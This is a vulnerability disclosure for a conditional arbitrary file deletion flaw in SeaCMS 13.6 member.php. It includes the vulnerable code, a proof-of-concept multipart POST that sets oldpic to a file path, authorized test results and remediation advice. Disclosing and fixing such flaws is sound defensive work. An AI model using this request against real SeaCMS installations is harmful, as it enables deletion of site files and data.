# SeaCMS 13.6 Member `oldpic` Conditional Arbitrary File Deletion

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified when member avatar upload is enabled
- Component: `member.php`
- Vulnerability class: Path Traversal / Arbitrary File Deletion
- CWE: CWE-73, CWE-22
- Suggested CVSS v3.1: 6.5, `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`
- Authentication required: Low-privileged member
- User interaction: None
- Remote attack vector: Yes
- Configuration dependency: `$cfg_upic == '1'`

## Description

SeaCMS 13.6 contains a conditional arbitrary file deletion vulnerability in the member avatar upload branch. When member avatar upload is enabled, an authenticated member can upload a valid avatar image and submit an attacker-controlled `oldpic` value. After the upload succeeds, the server passes `oldpic` directly to `unlink()`.

The default remote environment did not enable avatar upload, but the deletion branch was verified by temporarily enabling `$cfg_upic='1'` in an authorized test environment and restoring the configuration afterwards.

## Root Cause

`seacms/member.php` deletes the client-controlled old avatar path:

```php
if($_FILES['image']['name'] !="" AND $cfg_upic=='1'){
    ...
    $picok=move_uploaded_file($file_tmp,$path2);
    if($picok AND $oldpic !='uploads/user/a.png'){unlink($oldpic);}
}
```

The code does not reload the old avatar path from the database, does not canonicalize the path, and does not restrict deletion to `uploads/user/`.

## Proof of Concept

When `$cfg_upic == '1'`, create a marker file under a directory writable by the web process, then submit a valid image upload:

```http
POST /member.php?action=chgpwdsubmit HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<member-session>
Content-Type: multipart/form-data; boundary=...

oldpwd=<current-password>
newpwd=
newpwd2=
email=audit@example.com
nickname=audit
oldpic=uploads/c002_delete_marker.txt
image=<valid PNG file>
```

## Observed Result

In the authorized remote validation, `$cfg_upic='1'` was temporarily enabled, a marker file was created at:

```text
uploads/c002_delete_marker_<timestamp>.txt
```

A low-privileged member uploaded a valid 1x1 PNG with `oldpic` pointing to that marker. After the request, the server was checked over SSH and the marker file was no longer present:

```text
uploads/c002_delete_marker_<timestamp>.txt: not found
```

The request later returned HTTP 500 during image post-processing, but the deletion occurs before that later failure and the uploaded avatar file was present, confirming the vulnerable deletion branch executed.

The test configuration, session, member row, marker, and uploaded avatar were cleaned up; `$cfg_upic` was restored to `UNSET`.

## Expected Result

A member should only be able to replace their own avatar. Client-controlled path values should never be used as arbitrary deletion targets.

## Remediation

- Read the old avatar path from the database instead of trusting `oldpic`.
- Use `realpath()` and enforce that the target remains under `uploads/user/`.
- Only delete the authenticated user's previous avatar file.
- Reject path traversal, absolute paths, and paths outside the avatar directory.
- Avoid suppressing errors for security-sensitive deletion operations.
